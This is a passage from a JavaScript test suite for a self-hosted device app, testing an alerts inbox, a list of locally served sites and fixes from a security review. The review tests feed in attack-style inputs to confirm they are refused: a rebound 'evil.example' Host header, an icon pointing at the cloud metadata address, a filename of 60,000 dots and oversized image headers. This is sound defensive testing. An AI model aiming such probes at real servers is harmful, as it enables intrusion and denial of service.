    const desk = app(K, 'inboxdesk001', 'Desktop', 'windows', from('100.64.93.1'));
    const phone = app(K, 'inboxphone01', 'Pixel', 'android', from('100.64.93.2'));
    for (const h of [desk, phone]) await s.req('GET', '/api/me', { headers: h });
    const api = (method, route, h = desk, body) => s.req(method, route, { headers: json(h), ...(body !== undefined && { body: JSON.stringify(body) }) });
    const notify = (route, { method = 'POST', body, headers = {} } = {}) => s.req(method, route, { headers: { ...from('100.64.93.9'), ...headers }, body });
    assert.ok((await s.req('GET', '/api/info', { headers: desk })).json.features.includes('inbox'));
    let r = await api('GET', '/api/inbox');
    assert.deepEqual([r.status, r.json.senders.map(x => x.id), r.json.alerts, r.json.read], [200, ['beam'], [], 0]);
    // An app's key: once, at the start.
    r = await api('POST', '/api/inbox/senders', desk, { name: '  Stock\u0000 Watcher ' });
    assert.equal(r.status, 201, r.body);
    const key = r.json.key;
    const stock = r.json.sender;
    assert.match(key, /^bn_[A-Za-z0-9_-]{32}$/);
    assert.deepEqual([stock.name, stock.muted, stock.count, r.json.topic, r.json.localServer, r.json.localUrl],
      ['Stock Watcher', false, 0, key, 'http://127.0.0.1:8791/notify', `http://127.0.0.1:8791/notify/${key}`]);
    assert.equal((await api('POST', '/api/inbox/senders', desk, { name: 'stock watcher' })).status, 409, 'the same name twice');
    assert.ok(!JSON.stringify((await api('GET', '/api/inbox')).json).includes(key), 'the key is never listed again');
    const fg = await openEvents(s.port, desk);
    const bg = await openEvents(s.port, phone, '/api/events?mode=background');
    await fg.wait('hello');
    await bg.wait('hello');
    await sleep(300);
    // 1. ntfy's JSON at the root (Stock Watcher's and SHOPTrend's way): a pop-up everywhere (urgent: the phone's
    // background stream hears it at once).
    const before = bg.events.length;
    r = await notify('/notify/', { body: JSON.stringify({ topic: key, title: 'Back in stock', message: 'U7 Pro\nus store', priority: 4, tags: ['package', 'star', 'u7-pro'],
      click: 'https://store.example.com/u7', actions: [{ action: 'view', label: 'Open in the store', url: 'https://store.example.com/u7' }, { action: 'http', label: 'Buy', url: 'https://store.example.com/buy' }] }), headers: { 'Content-Type': 'application/json' } });
    assert.equal(r.status, 200, r.body);
    assert.deepEqual({ ...r.json, id: 0, time: 0, expires: 0 }, { id: 0, time: 0, expires: 0, event: 'message', topic: key, message: 'U7 Pro\nus store', title: 'Back in stock', priority: 4, tags: ['u7-pro'], click: 'https://store.example.com/u7' });
    let ev = (await bg.wait('inbox', d => d.alert.title === 'Back in stock', 1500)).data;
    assert.ok(bg.events.length > before);
    assert.deepEqual({ ...ev.alert, id: 0, at: 0 }, { id: 0, at: 0, sender: stock.id, title: 'Back in stock', text: 'U7 Pro\nus store', priority: 4, emojis: '📦\u2b50', tags: ['u7-pro'],
      click: 'https://store.example.com/u7', actions: [{ label: 'Open in the store', url: 'https://store.example.com/u7' }, { label: 'Buy', http: true }] }); // (1.48: an http action, its label only)
    assert.deepEqual([ev.notify, ev.sender.name, ev.sender.count], [true, 'Stock Watcher', 1]);
    // 2. ntfy's text and headers (any case, short names, RFC 2047): low priority only lists (held on a background stream).
    r = await notify(`/notify/${key}`, { body: 'Disk at 92%', headers: { T: '=?UTF-8?B?8J+SviBEaXNr?=', 'X-PRIORITY': 'low', ta: 'warning, cd' } });
    assert.equal(r.status, 200, r.body);
    ev = (await fg.wait('inbox', d => d.alert.text === 'Disk at 92%', 1500)).data;
    assert.deepEqual([ev.alert.title, ev.alert.priority, ev.alert.emojis, ev.notify], ['💾 Disk', 2, '⚠️💿', false]);
    await sleep(300);
    assert.ok(!bg.events.some(e => e.event === 'inbox' && e.data.alert.text === 'Disk at 92%'), 'not urgent: held until the heartbeat');
    // 3. GET …/trigger with query parameters; an access token instead of the key as the topic (Bearer, Basic, ?auth=).
    r = await notify(`/notify/${key}/trigger?title=Hi&message=there&p=5`, { method: 'GET' });
    assert.deepEqual([r.status, r.json.title, r.json.message, r.json.priority], [200, 'Hi', 'there', 5]);
    r = await notify('/notify/printer', { body: 'Bearer works', headers: { Authorization: `Bearer ${key}` } });
    assert.equal(r.status, 200, r.body);
    r = await notify('/notify/printer', { body: 'Basic works', headers: { Authorization: `Basic ${Buffer.from(`:${key}`).toString('base64')}` } });
    assert.equal(r.status, 200, r.body);
    r = await notify(`/notify/printer?auth=${Buffer.from(`Bearer ${key}`).toString('base64')}`, { body: 'auth= works' });
    assert.equal(r.status, 200, r.body);
    // 4. A webhook's JSON at the key's own address: PingerPlot's, the print server's.
    r = await notify(`/notify/${key}`, { body: JSON.stringify({ app: 'PingerPlot', event: 'alert', target: 'example.com', text: 'Loss 20% at example.com', time: 1 }), headers: { 'Content-Type': 'application/json' } });
    assert.deepEqual([r.status, r.json.message, r.json.priority], [200, 'Loss 20% at example.com', 4]);
    r = await notify(`/notify/${key}`, { body: JSON.stringify({ title: 'Out of paper', message: '2 prints waiting' }) });
    assert.deepEqual([r.status, r.json.title, r.json.message, r.json.priority], [200, 'Out of paper', '2 prints waiting', undefined]);
    // 5. Refused: no key, a wrong one, a bad priority, a binary body, a subscription, a path that isn't one.
    for (const [route, opts, status, code] of [
      ['/notify/bn_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA', { body: 'x' }, 403, 40301],
      ['/notify/', { body: JSON.stringify({ topic: 'mytopic', message: 'x' }) }, 403, 40301],
      ['/notify/', { body: 'not json' }, 400, 40024],
      [`/notify/${key}`, { body: 'x', headers: { Priority: 'loud' } }, 400, 40000],
      [`/notify/${key}`, { body: Buffer.from([0x89, 0x50, 0x4e, 0x47, 0, 0, 1]) }, 400, 40000],
      [`/notify/${key}`, { method: 'GET' }, 405, 40501],
      [`/notify/${key}/json`, { method: 'GET' }, 404, 40401],
      [`/notify/${key}`, { body: Buffer.alloc(70 * 1024, 65) }, 413, 41301],
    ]) {
      r = await notify(route, opts);
      assert.deepEqual([r.status, r.json?.code, r.json?.http], [status, code, status], `${route} ${r.body}`);
    }
    // From this PC itself (no proxy in between): where it came from is this computer's name.
    r = await s.req('POST', `/notify/${key}`, { body: 'from here' });
    assert.deepEqual([r.status, (await fg.wait('inbox', d => d.alert.text === 'from here', 1500)).data.alert.from], [200, os.hostname()]);
    // 6. Muted, then snoozed: listed, no pop-up. Neither for long: a snooze is at most 7 days.
    assert.equal((await api('PATCH', `/api/inbox/senders/${stock.id}`, desk, { muted: true })).json.sender.muted, true);
    await notify(`/notify/${key}`, { body: 'muted one', headers: { p: '5' } });
    assert.equal((await fg.wait('inbox', d => d.alert.text === 'muted one', 1500)).data.notify, false);
    await api('PATCH', `/api/inbox/senders/${stock.id}`, desk, { muted: false, snoozeUntil: Date.now() + 3600e3 });
    await notify(`/notify/${key}`, { body: 'snoozed one', headers: { p: '4' } });
    assert.equal((await fg.wait('inbox', d => d.alert.text === 'snoozed one', 1500)).data.notify, false);
    assert.equal((await api('PATCH', `/api/inbox/senders/${stock.id}`, desk, { snoozeUntil: Date.now() + 8 * 86400e3 })).status, 400);
    await api('PATCH', `/api/inbox/senders/${stock.id}`, desk, { snoozeUntil: 0, name: 'UniFi Stock Watcher' });
    await fg.wait('inbox-changed');
    // 7. Beam's own alerts are there too (no second pop-up: `alert` does that).
    await s.req('PUT', '/api/devices/me/status', { headers: json(phone), body: JSON.stringify({ battery: { level: 40, charging: false } }) });
    await s.req('PUT', '/api/devices/me/status', { headers: json(phone), body: JSON.stringify({ battery: { level: 12, charging: false } }) });
    ev = (await fg.wait('inbox', d => d.alert.sender === 'beam', 2000)).data;
    assert.deepEqual([ev.alert.priority, ev.alert.emojis, ev.notify, ev.sender.name], [4, '⚠️', false, 'Beam']);
    assert.match(ev.alert.text, /Pixel's battery is at 12%/);
    // 8. The list: newest first; read marks are this device's (its other streams hear them).
    r = await api('GET', '/api/inbox');
    assert.deepEqual(r.json.senders.map(x => [x.id === 'beam' ? 'beam' : 'app', x.name, x.count ?? null]), [['beam', 'Beam', null], ['app', 'UniFi Stock Watcher', 11]]);
    assert.equal(r.json.alerts[0].sender, 'beam');
    assert.equal(r.json.alerts.at(-1).title, 'Back in stock');
    const newest = r.json.alerts[0].at;
    r = await api('PUT', '/api/inbox/read', desk, { at: newest });
    assert.deepEqual([r.status, r.json.read], [200, newest]);
    await fg.wait('inbox-read', d => d.at === newest, 1500);
    assert.equal((await api('GET', '/api/inbox', phone)).json.read, 0, 'the phone hasn’t looked yet');
    // 9. A new key: the old one stops. Delete one alert; clear Beam's; remove the app (its alerts go too).
    r = await api('POST', `/api/inbox/senders/${stock.id}/key`, desk, {});
    const key2 = r.json.key;
    assert.ok(key2 !== key && /^bn_/.test(key2));
    assert.equal((await notify(`/notify/${key}`, { body: 'old key' })).status, 403);
    assert.equal((await notify(`/notify/${key2}`, { body: 'new key' })).status, 200);
    let list = (await api('GET', '/api/inbox')).json.alerts;
    const one = list.find(a => a.text === 'new key');
    assert.equal((await api('DELETE', `/api/inbox/alerts/${one.id}`)).json.deleted, 1);
    assert.equal((await api('DELETE', `/api/inbox/alerts/${one.id}`)).status, 404);
    assert.ok((await api('DELETE', '/api/inbox/alerts?sender=beam')).json.deleted >= 1);
    list = (await api('GET', '/api/inbox')).json.alerts;
    assert.ok(!list.some(a => a.sender === 'beam' || a.text === 'new key'));
    // 10. Kept across a restart (the key still works); never an alert's words in the log. (A stop here is a kill: the
    // save goes first.)
    await waitFor(() => { // (1.60: the read mark too: the count alone could match an earlier save)
      try { const kept = JSON.parse(fs.readFileSync(path.join(s.data, 'inbox.json'), 'utf8')); return kept.alerts.length === list.length && Object.values(kept.read).includes(newest); } catch { return false; }
    }, 3000);
    await s.stop();
    const s2 = await startServer('inbox', 8791, { keep: true, env: { BEAM_TEST_DISK: roomy } });
    try {
      r = await s2.req('GET', '/api/inbox', { headers: json(desk) });
      assert.deepEqual([r.json.senders[1].name, r.json.alerts.length, r.json.read], ['UniFi Stock Watcher', list.length, newest]);
      assert.equal((await s2.req('POST', `/notify/${key2}`, { headers: from('100.64.93.9'), body: 'after the restart' })).status, 200);
      assert.equal((await s2.req('DELETE', `/api/inbox/senders/${stock.id}`, { headers: json(desk) })).status, 204);
      r = await s2.req('GET', '/api/inbox', { headers: json(desk) });
      assert.deepEqual([r.json.senders.length, r.json.alerts.length], [1, 0]);
      assert.equal((await s2.req('POST', `/notify/${key2}`, { headers: from('100.64.93.9'), body: 'removed' })).status, 403);
      const out = s.out + s2.out;
      assert.match(out, /Desktop added Stock Watcher to the apps that send alerts/);
      assert.match(out, /Stock Watcher posted an alert/);
      assert.match(out, /Refused an alert from/);
      assert.ok(!/U7 Pro|Disk at 92|Loss 20%|Out of paper|muted one|after the restart/.test(out), 'no alert’s words in the log');
      assert.ok(!out.includes(key) && !out.includes(key2), 'no key in the log');
    } finally { await s2.stop(); }
    fg.close();
    bg.close();
  } finally { await s.stop(); }
});

test('1.33 Alerts inbox: only trusted sign-ins see it, change it or hear it; an app that isn’t one is limited (20 wrong keys from one address: 429); 60 alerts a minute an app', async () => {
  const ts = await fakeTailscale({ whois: { '100.64.94.5': { login: 'alice@example.com', node: 'alice-tablet' } } });
  const s = await startServer('inbox-trust', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket, BEAM_TAILSCALE_OWNERS: 'alice@example.com' } });
  try {
    const desk = app(s.key, 'inboxdesk002', 'Desktop', 'windows', from('100.64.94.1'));
    await s.req('GET', '/api/me', { headers: desk });
    let r = await post(s, '/api/autopair', { client: 'app', name: 'Tablet', platform: 'android' }, viaServe('100.64.94.5', 'alice@example.com'));
    assert.equal(r.status, 200, r.body);
    const tablet = { Authorization: `Bearer ${r.json.key}`, 'X-Beam-Device-Id': r.json.you, 'X-Beam-Platform': 'android', ...from('100.64.94.5') };
    for (const [method, route, body] of [['GET', '/api/inbox'], ['POST', '/api/inbox/senders', { name: 'Sneaky' }], ['PUT', '/api/inbox/read', { at: 1 }], ['DELETE', '/api/inbox/alerts?sender=beam']]) {
      r = await s.req(method, route, { headers: json(tablet), ...(body && { body: JSON.stringify(body) }) });
      assert.deepEqual([r.status, r.json?.reason], [403, 'trusted'], `${method} ${route}`);
    }
    const key = (await post(s, '/api/inbox/senders', { name: 'Printer' }, desk)).json.key;
    const tabEv = await openEvents(s.port, tablet);
    const deskEv = await openEvents(s.port, desk);
    await tabEv.wait('hello');
    await deskEv.wait('hello');
    assert.equal((await s.req('POST', `/notify/${key}`, { headers: from('100.64.94.9'), body: 'for the trusted' })).status, 200);
    await deskEv.wait('inbox', d => d.alert.text === 'for the trusted', 1500);
    await sleep(300);
    assert.ok(!tabEv.events.some(e => e.event.startsWith('inbox')), 'an untrusted stream hears none of it');
    for (let i = 0; i < 60; i++) await s.req('POST', `/notify/${key}`, { headers: from('100.64.94.9'), body: `n${i}` });
    r = await s.req('POST', `/notify/${key}`, { headers: from('100.64.94.9'), body: 'one too many' });
    assert.deepEqual([r.status, r.json.code], [429, 42908]);
    assert.ok(Number(r.headers['retry-after']) > 0);
    for (let i = 0; i < 20; i++) await s.req('POST', '/notify/bn_BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB', { headers: from('100.64.94.8'), body: 'x' });
    r = await s.req('POST', `/notify/${key}`, { headers: from('100.64.94.8'), body: 'right key, too late' });
    assert.deepEqual([r.status, r.json.code], [429, 42901], 'that address is held back a while');
    tabEv.close();
    deskEv.close();
  } finally { await s.stop(); await ts.close(); }
});

test('1.31 Sites: a PC’s own pages at its Tailscale name, checked (title, icon, a sign-in redirect, one that’s down); add, rename, hide, show, remove; kept across a restart and in an export', async () => {
  // Made-up pages: a trend viewer with an icon, a camera whose / redirects to its sign-in page, and a closed port.
  const png = side => { const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(side, 0); ihdr.writeUInt32BE(side, 4); ihdr[8] = 8; ihdr[9] = 6;
    return Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13]), Buffer.from('IHDR'), ihdr, Buffer.alloc(40, 7)]); };
  const PNG = png(32);
  const pages = http.createServer((req, res) => {
    if (req.url === '/i.png') { res.writeHead(200, { 'Content-Type': 'image/png' }); return res.end(PNG); }
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end('<!doctype html><html><head><title>Shop &amp; Trends</title><link rel="icon" type="image/png" href="/i.png"></head><body>hi</body></html>');
  });
  const camera = http.createServer((req, res) => {
    if (req.url === '/') { res.writeHead(302, { Location: '/login' }); return res.end(); }
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end('<title>Sign in · Camera</title>');
  });
  await new Promise(r => pages.listen(8796, '127.0.0.1', r));
  await new Promise(r => camera.listen(8797, '127.0.0.1', r));
  // The PC's Tailscale name is "localhost" here, so its found page is this test's own.
  const ts = await fakeTailscale({ peers: [{ name: 'shop-pc', ips: ['100.64.70.1'], dns: 'localhost.' }] });
  const env = { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket };
  const s = await startServer('sites131', 8791, { env });
  try {
    const K = s.key;
    const phone = app(K, 'phone00s131', 'Phone', 'android');
    const pairKey = (await s.req('GET', '/api/pair', { headers: phone })).json.key;
    const pc = app(pairKey, 'shoppc00s131', 'Shop PC', 'windows', from('100.64.70.1'));
    assert.equal((await s.req('GET', '/api/me', { headers: pc })).status, 200);
    assert.ok((await s.req('GET', '/api/info', { headers: phone })).json.features.includes('sites'));
    const ev = await openEvents(s.port, phone);
    await ev.wait('hello');

    // The PC reports what it serves (bad reports are refused).
    const status = body => s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify(body) });
    for (const bad of [[{ port: 0, title: 'x' }], [{ port: 8796, title: '' }], [{ port: 8796, title: 'x', path: '/' }], 'x']) {
      assert.equal((await status({ sites: bad })).status, 400, JSON.stringify(bad));
    }
    assert.equal((await status({ sites: [{ port: 8796, title: 'Shop Trends' }] })).status, 204);
    await ev.wait('sites');
    const list = async () => (await s.req('GET', '/api/sites', { headers: phone })).json;
    const checked = async () => waitFor(async () => { const l = await list(); return !l.checking && l.sites.every(x => x.up !== undefined) && l; }, 8000);
    let l = await checked();
    let found = l.sites.find(x => x.kind === 'found');
    assert.deepEqual(pick(found, ['id', 'url', 'host', 'name', 'deviceName', 'up']),
      { id: 'shoppc00s131.8796', url: 'http://localhost:8796/', host: 'localhost:8796', name: 'Shop Trends', deviceName: 'Shop PC', up: true });
    assert.equal(found.icon, `data:image/png;base64,${PNG.toString('base64')}`, 'its icon, from the page');
    // (1.34.1, the 2026-11-14 audit) an icon whose header says it's huge isn't kept; one on another machine isn't fetched
    const served = body => async () => ({ status: 200, headers: {}, stream: require('node:stream').Readable.from([body]) });
    assert.equal(await sitesLib.fetchIcon(served(png(6000)), 'http://localhost:8796/big.png'), null, 'a 6000×6000 icon');
    assert.equal(await sitesLib.fetchIcon(served(png(512)), 'http://localhost:8796/ok.png'), `data:image/png;base64,${png(512).toString('base64')}`, '512 a side is fine');
    assert.equal(sitesLib.iconHref('<link rel="icon" href="http://169.254.169.254/x.png">', 'http://localhost:8796/'), 'http://localhost:8796/favicon.ico', 'only its own machine');
    assert.equal(sitesLib.iconHref('<link rel="icon" href="/a/i.png">', 'http://localhost:8796/'), 'http://localhost:8796/a/i.png');
    assert.equal(sitesLib.iconHref('<link rel="icon" href="http://localhost:9000/i.png">', 'http://localhost:8796/'), 'http://localhost:9000/i.png', 'another port there is fine');
    assert.equal((await s.req('GET', '/api/devices', { headers: phone })).json.devices.find(d => d.id === 'shoppc00s131').status.sites, undefined, 'not in the device list');

    // Added by hand: "localhost:8797" means http; its title is the sign-in page's (one redirect followed).
    let r = await post(s, '/api/sites', { url: 'localhost:8797' }, phone);
    assert.equal(r.status, 201, r.body);
    const cam = r.json.site;
    assert.deepEqual(pick(cam, ['kind', 'url', 'name', 'up']), { kind: 'added', url: 'http://localhost:8797/', name: 'Sign in · Camera', up: true });
    for (const [body, code] of [[{ url: 'http://localhost:8797' }, 409], [{ url: 'http://localhost:8796/' }, 409], [{ url: 'ftp://pi/' }, 400], [{ url: 'http://me:secret@pi/' }, 400], [{}, 400], [{ url: 'http://pi/', name: 5 }, 400]]) {
      r = await post(s, '/api/sites', body, phone);
      assert.equal(r.status, code, `${JSON.stringify(body)}: ${r.body}`);
    }
    r = await post(s, '/api/sites', { url: 'http://127.0.0.1:8798/', name: 'Old printer' }, phone);
    assert.equal(r.status, 201, r.body);
    const down = r.json.site;
    assert.deepEqual(pick(down, ['name', 'up', 'problem']), { name: 'Old printer', up: false, problem: 'nothing answers on that port' });

    // Rename (null: the page's own title again), hide and show a found one; an added one is removed, not hidden.
    const patch = (id, body) => s.req('PATCH', `/api/sites/${id}`, { headers: json(phone), body: JSON.stringify(body) });
    r = await patch(found.id, { name: '  Trends‮ ' });
    assert.deepEqual([r.status, r.json.site.name, r.json.site.renamed], [200, 'Trends', true]);
    r = await patch(found.id, { name: null });
    assert.deepEqual([r.json.site.name, r.json.site.renamed], ['Shop Trends', undefined]);
    r = await patch(found.id, { hidden: true });
    assert.equal(r.json.site.hidden, true);
    assert.equal((await s.req('DELETE', `/api/sites/${found.id}`, { headers: phone })).status, 400, 'a found one is hidden, not removed');
    assert.equal((await patch(found.id, { url: 'http://x/' })).status, 400, 'a found one keeps its address');
    assert.equal((await patch(cam.id, { hidden: true })).status, 400);
    assert.equal((await patch('zzzzzzzz', { name: 'x' })).status, 404);
    r = await post(s, '/api/sites', { url: 'http://localhost:8796/' }, phone);
    assert.deepEqual([r.status, r.json.site.kind, r.json.site.hidden], [200, 'found', undefined], 'adding its address shows it again');
    r = await patch(cam.id, { name: 'Front door' });
    assert.equal(r.json.site.name, 'Front door');
    assert.equal((await s.req('DELETE', `/api/sites/${down.id}`, { headers: phone })).status, 204);
    l = await list();
    assert.deepEqual(l.sites.map(x => x.name), ['Front door', 'Shop Trends'], 'by name');
    assert.equal((await s.req('POST', '/api/sites/check', { headers: phone })).status, 202);

    // A PC that stops serving: its page leaves the list.
    assert.equal((await status({ sites: [] })).status, 204);
    assert.deepEqual((await list()).sites.map(x => x.name), ['Front door']);
    assert.equal((await status({ sites: [{ port: 8796, title: 'Shop Trends' }] })).status, 204);
    await patch(found.id, { name: 'Trends' });

    // Kept: the added one and the found one's name, after a restart and in an export.
    await waitFor(() => { try { return fs.readFileSync(path.join(s.data, 'sites.json'), 'utf8').includes('"Trends"'); } catch { return false; } }, 3000); // (stop kills it)
    await s.stop();
    const again = await startServer('sites131', 8791, { keep: true, env });
    try {
      l = (await again.req('GET', '/api/sites', { headers: phone })).json;
      assert.deepEqual(l.sites.map(x => [x.kind, x.name]), [['added', 'Front door'], ['found', 'Trends']], JSON.stringify(l.sites.map(x => pick(x, ['kind', 'name', 'url']))));
      const exp = await again.req('GET', '/api/admin/export', { headers: phone, raw: true });
      assert.equal(exp.status, 200);
      assert.ok(tarNames(exp.body).includes('sites.json'));
    } finally { await again.stop(); }
  } finally {
    await s.stop();
    await ts.close();
    await new Promise(r => pages.close(r));
    await new Promise(r => camera.close(r));
  }
});

test('2026-11-05 review: no taking a device that has a sign-in; automatic sign-ins and wakes limited; a rebound page can’t sign in; a removed device’s links stop', async () => {
  const ts = await fakeTailscale({ whois: {
    '100.64.31.10': { login: 'alice@example.com', node: 'alice-laptop' },
    '100.64.31.11': { login: 'alice@example.com', node: 'alice-tablet' },
    '100.64.31.12': { login: 'alice@example.com', node: 'alice-phone' },
    '100.64.31.13': { login: 'alice@example.com', node: 'alice-ipad' },
  } });
  const s = await startServer('review1105', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket, BEAM_WOL_TARGETS: '127.0.0.1:8798' } });
  try {
    // the first device of a new Beam (trusted), then a tablet Tailscale signs in (not approved yet)
    let r = await post(s, '/api/autopair', { client: 'app', name: 'Alice laptop', platform: 'windows' }, viaServe('100.64.31.10', 'alice@example.com'));
    assert.equal(r.status, 200, r.body);
    const laptop = app(r.json.key, r.json.you);
    r = await post(s, '/api/autopair', { client: 'app', name: 'Alice tablet', platform: 'android' }, viaServe('100.64.31.11', 'alice@example.com'));
    assert.equal(r.status, 200, r.body);
    const tabletId = r.json.you;
    const tablet = app(r.json.key, tabletId, 'Alice tablet', 'android');
    // H1: a program on another of her machines names the tablet's id: it gets a device of its own
    r = await post(s, '/api/autopair', { client: 'app', name: 'Alice tablet', platform: 'android', deviceId: tabletId }, viaServe('100.64.31.12', 'alice@example.com'));
    assert.equal(r.status, 200, r.body);
    assert.notEqual(r.json.you, tabletId, 'not the tablet’s id');
    const other = app(r.json.key, r.json.you, 'Alice tablet', 'android');
    await waitFor(() => /named the device id of Alice tablet, which has a sign-in already/.test(s.out), 3000);
    assert.equal((await s.req('GET', '/api/devices', { headers: laptop })).json.devices.find(d => d.id === tabletId).signIns, undefined, 'one sign-in: no count shown');
    // the setup check is for trusted sign-ins; approving the tablet approves its own sign-in, not the other program's
    assert.equal((await s.req('GET', '/api/setup', { headers: tablet })).status, 403);
    r = await s.req('PUT', `/api/devices/${tabletId}/trust`, { headers: json(laptop), body: JSON.stringify({ trusted: true }) });
    assert.equal(r.status, 200, r.body);
    assert.equal((await s.req('GET', '/api/setup', { headers: tablet })).status, 200, 'the tablet is approved');
    assert.equal((await s.req('GET', '/api/setup', { headers: other })).status, 403, 'the other program isn’t');

    // M19: a page whose name was rebound to this machine can set X-Forwarded-Host, never the Host header itself
    r = await post(s, '/api/autopair', { client: 'app' }, viaServe('100.64.31.10', 'alice@example.com', { Host: 'evil.example:8791', 'X-Forwarded-Host': '127.0.0.1' }));
    assert.deepEqual([r.status, r.json.reason], [403, 'host']);

    // M20: at most 10 automatic sign-ins in 10 minutes from one machine
    for (let i = 0; i < 10; i++) assert.equal((await post(s, '/api/autopair', { client: 'app', name: `iPad ${i}`, platform: 'ios' }, viaServe('100.64.31.13', 'alice@example.com'))).status, 200);
    r = await post(s, '/api/autopair', { client: 'app', name: 'iPad 10', platform: 'ios' }, viaServe('100.64.31.13', 'alice@example.com'));
    assert.deepEqual([r.status, r.json.reason], [429, 'rate']);
    // (1.35.2, the 2026-11-21 audit's finding 1) refused again within the minute: when the minute's summary comes the
    // server goes on (its log call had no summary: "more is not a function" crashed it)
    r = await post(s, '/api/autopair', { client: 'app', name: 'iPad 11', platform: 'ios' }, viaServe('100.64.31.13', 'alice@example.com'));
    assert.deepEqual([r.status, r.json.reason], [429, 'rate']);
    await waitFor(() => /Refused 1 more automatic sign-in from /.test(s.out), 5000);
    await sleep(300);
    assert.equal((await s.req('GET', '/api/hello')).status, 200, 'still answering');
    assert.doesNotMatch(s.out, /Crashed|more is not a function/);
    assert.equal((await post(s, '/api/autopair', { client: 'app', name: 'Another phone', platform: 'android' }, viaServe('100.64.31.12', 'alice@example.com'))).status, 200, 'another machine isn’t held back');

    // M21: the links a device made stop when it's removed
    const { key: pairKey } = (await s.req('GET', '/api/pair', { headers: tablet })).json;
    assert.match(pairKey, /^bp_/);
    assert.equal((await s.req('DELETE', `/api/devices/${tabletId}`, { headers: laptop })).status, 204);
    await waitFor(() => /Dropped 1 pairing link made by Alice tablet/.test(s.out), 3000);
    r = await s.req('GET', `/?key=${encodeURIComponent(pairKey)}`, { headers: from('100.64.31.11') });
    assert.ok(!/beam_key=bt_/.test([].concat(r.headers['set-cookie'] || []).join(';')), 'the link signs nothing in');

    // M22: only a PC whose Beam app proves itself (its key) is woken, a few times a minute per asker
    await s.req('PUT', '/api/devices/me/status', { headers: json(other), body: JSON.stringify({ macs: ['0a:1b:2c:3d:4e:5f'] }) });
    r = await s.req('POST', `/api/devices/${other['X-Beam-Device-Id']}/wake`, { headers: other });
    assert.equal(r.status, 409, 'a device without a key isn’t woken');
    const pc = app(s.key, 'officepc111', 'Office PC', 'windows', { 'X-Beam-Device-Key': deviceKey() });
    await s.req('GET', '/api/me', { headers: pc });
    await s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify({ macs: ['0a:1b:2c:3d:4e:5f'] }) });
    for (let i = 0; i < 6; i++) assert.equal((await s.req('POST', '/api/devices/officepc111/wake', { headers: laptop })).status, 200);
    assert.equal((await s.req('POST', '/api/devices/officepc111/wake', { headers: laptop })).status, 429, 'the seventh in a minute');

    // M18: only a file's own name (on NTFS the other spellings were the same file and each a new cache entry)
    assert.equal((await s.req('GET', '/core.js')).status, 200);
    assert.equal((await s.req('GET', '/CORE.JS')).status, 404);
    assert.equal((await s.req('GET', '/Core.js')).status, 404);

    // M1: a long run of dots in a name is cleaned in linear time
    const t0 = Date.now();
    r = await post(s, '/api/uploads', { name: `a${'.'.repeat(60000)}a.txt`, size: 1, to: [] }, laptop);
    assert.equal(r.status, 201, r.body);
    assert.ok(Date.now() - t0 < 2000, `cleaned in ${Date.now() - t0} ms`);

    // M8: a thumbnail whose header says it's bigger than 2048 px a side is refused
    const item = await upload(s, laptop, 'photo.png', Buffer.from('not really a png'));
    const sof = (h, w) => Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xc0, 0x00, 0x11, 0x08, h >> 8, h & 255, w >> 8, w & 255, 0x03]), Buffer.alloc(32)]);
    r = await s.req('PUT', `/api/items/${item.id}/thumb`, { headers: { ...laptop, 'Content-Type': 'image/jpeg' }, body: sof(8000, 8000) });
    assert.equal(r.status, 400, r.body);
    r = await s.req('PUT', `/api/items/${item.id}/thumb`, { headers: { ...laptop, 'Content-Type': 'image/jpeg' }, body: sof(480, 640) });
    assert.equal(r.status, 204, r.body);
  } finally { await s.stop(); await ts.close(); }
});

test('1.29.4 Remote control: the link between the PC and its viewer, from their speed tests where they are now, goes with the request', async () => {
  const t = await rcSetup('rc-link');
  try {
    const { s, pc, laptop, status, start, rc } = t;
    const peer = node => t.ts.peers.find(p => p.name === node).info;
    Object.assign(peer('desk'), { Active: true, CurAddr: '198.51.100.7:41641' });
    Object.assign(peer('robin-laptop'), { Active: true, CurAddr: '203.0.113.9:41641' });
    await status(pc, { remoteControl: true, locked: false });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    await pcEv.wait('hello');
    // (Tailscale's look now: past the test server's 300 ms reuse of a status answer)
    const look = async () => { await sleep(400); return s.req('GET', '/api/connections', { headers: laptop }); };
    const ask = async () => {
      const r = await start(laptop);
      assert.equal(r.status, 201, r.body);
      const asked = (await pcEv.wait('rc-request', d => d.id === r.json.id, 1000)).data;
      assert.equal((await rc('POST', `sessions/${r.json.id}/end`, laptop, { reason: 'stopped' })).status, 204);
      return asked.link;
    };
    await look();
    assert.equal(await ask(), undefined, 'no speed tests yet: nothing');
    assert.equal((await post(s, '/api/speedtest/result', { down: 60, up: 10 }, laptop)).status, 200);
    assert.equal((await post(s, '/api/speedtest/result', { down: 500, up: 30 }, pc)).status, 200);
    assert.equal(await ask(), 30, 'the smaller of the PC\'s upload (30) and the laptop\'s download (60)');
    const r = await post(s, '/api/speedtest/result', { down: 25, up: 10 }, laptop);
    assert.deepEqual(Object.keys(r.json.speed).sort(), ['at', 'down', 'up'], 'where it was taken stays on the server');
    assert.deepEqual(Object.keys((await look()).json.machines.find(m => m.id === 'rclaptop001').speed).sort(), ['at', 'down', 'up'], '...in Connections too');
    assert.equal(await ask(), 25, 'its latest test');
    await sleep(300);
    const saved = JSON.parse(fs.readFileSync(path.join(s.data, 'devices.json'), 'utf8'));
    const kept = (saved.devices || saved).rclaptop001.speed;
    assert.match(kept.where, /^[a-f0-9]{16}$/, `kept with the device, hashed: ${JSON.stringify(kept)}`);
    assert.ok(!JSON.stringify(saved).includes('203.0.113.9'), 'never the address itself');
    peer('robin-laptop').CurAddr = '192.0.2.50:41641';
    await look();
    assert.equal(await ask(), undefined, 'the laptop somewhere else now: its test doesn\'t count');
    peer('robin-laptop').CurAddr = '203.0.113.9:41641';
